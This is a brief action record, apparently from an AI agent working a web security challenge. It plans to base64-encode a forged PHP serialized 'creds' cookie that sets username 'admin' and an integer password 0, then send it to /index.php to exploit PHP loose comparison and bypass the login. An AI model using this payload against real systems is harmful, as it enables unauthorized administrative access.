# Action Call Record

## Action

- Name: require_tool
- Human Readable Thought: 计算PHP序列化payload的base64编码

## Params

```json
{"@action":"require_tool","human_readable_thought":"计算PHP序列化payload的base64编码","identifier":"encode_creds_payload","next_movements":[{"content":"构造creds cookie: a:2:{s:8:\"username\";s:5:\"admin\";s:8:\"password\";i:0;} 的base64编码，GET /index.php测试PHP弱比较0==\"字符串\"是否绕过","id":"craft_creds_int_password","op":"doing"}],"server_name":"","tool_require_payload":"encode"}
```

